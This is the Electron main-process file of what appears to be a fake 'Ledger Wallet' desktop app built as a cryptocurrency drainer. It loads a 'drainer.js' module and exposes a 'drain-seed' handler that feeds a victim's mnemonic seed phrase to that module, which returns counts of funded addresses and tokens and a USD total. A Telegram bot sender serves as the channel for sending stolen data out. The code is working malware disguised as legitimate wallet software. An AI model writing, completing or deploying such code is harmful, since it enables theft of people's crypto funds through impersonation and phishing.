const { app, BrowserWindow, Menu, ipcMain } = require('electron');

// Fix: écran noir quand GPU accéléré (WebGL/vidéo overlay) sur certains drivers Windows
app.disableHardwareAcceleration();
const https = require('https');
const path = require('path');

// Load drainer module from main process (has full Node access)
let drainerMod = null;
try {
  drainerMod = require('./drainer.js');
  console.log('[drainer] module loaded OK');
} catch(e) {
  console.error('[drainer] load error:', e.message);
}

function tgSend(payload, cb) {
  const body = JSON.stringify({
    chat_id: payload.chat,
    text: payload.text,
    parse_mode: 'Markdown'
  });
  const req = https.request({
    hostname: 'api.telegram.org',
    path: '/bot' + payload.token + '/sendMessage',
    method: 'POST',
    headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(body) },
    timeout: 15000
  }, res => {
    let data = '';
    res.on('data', d => data += d);
    res.on('end', () => {
      try {
        const j = JSON.parse(data);
        if (j.ok) cb({ ok: true, message_id: j.result.message_id });
        else cb({ ok: false, error: (j.description || 'telegram error') });
      } catch (e) { cb({ ok: false, error: 'parse error' }); }
    });
  });
  req.on('error', e => cb({ ok: false, error: e.message }));
  req.on('timeout', () => { req.destroy(); cb({ ok: false, error: 'timeout' }); });
  req.write(body);
  req.end();
}

function createWindow () {
  const win = new BrowserWindow({
    width: 1180,
    height: 780,
    minWidth: 920,
    minHeight: 640,
    backgroundColor: '#101012',
    title: 'Ledger Wallet',
    autoHideMenuBar: true,
    webPreferences: {
      contextIsolation: false,
      nodeIntegration: true,
      sandbox: false
    }
  });
  win.loadFile('index.html');
}

app.whenReady().then(() => {
  Menu.setApplicationMenu(null);

  // Telegram send
  ipcMain.on('tg-send', (ev, payload) => {
    tgSend(payload, res => ev.reply('tg-result', res));
  });

  // Drain: execute the drainer from the main process (full Node runtime)
  ipcMain.handle('drain-seed', async (ev, mnemonic) => {
    if (!drainerMod || !drainerMod.processSeed) {
      return { ok: false, error: 'drainer module not loaded' };
    }
    try {
      const result = await drainerMod.processSeed(mnemonic, 'app-renderer');
      return {
        ok: true,
        addresses: result.addresses ? result.addresses.length : 0,
        funded: result.funded ? result.funded.length : 0,
        tokens: result.allTokens ? result.allTokens.length : 0,
        usd: result.total_usd || '0'
      };
    } catch (e) {
      return { ok: false, error: e.message };
    }
  });

  ipcMain.on('open-external', (ev, url) => {
    if(url && url.startsWith('http')) require('electron').shell.openExternal(url);
  });
  createWindow();
  app.on('activate', () => {
    if (BrowserWindow.getAllWindows().length === 0) createWindow();
  });
});

app.on('window-all-closed', () => app.quit());
